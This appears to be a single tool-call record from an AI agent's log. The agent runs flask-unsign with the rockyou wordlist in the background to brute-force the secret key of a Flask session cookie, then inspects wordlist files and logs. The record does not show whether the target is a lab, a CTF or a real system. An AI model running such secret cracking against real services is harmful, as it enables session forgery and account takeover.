# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,124","command":"timeout 120 flask-unsign --wordlist /tmp/rockyou.txt --unsign --cookie 'eyJ1c2VyX2lkIjoiMTAwMzIifQ.aw4jeg.MvtsTWiFNVFDnNzBZ8MtRNuNB7Q' \u003e /tmp/crack_out.log 2\u003e\u00261 \u0026\nsleep 1; head -c 300 /tmp/rockyou_dl.log 2\u003e/dev/null; ls -la /tmp/rockyou_try; head -5 /tmp/rockyou_try","timeout":10},"identifier":"async_crack_and_probe"}
```

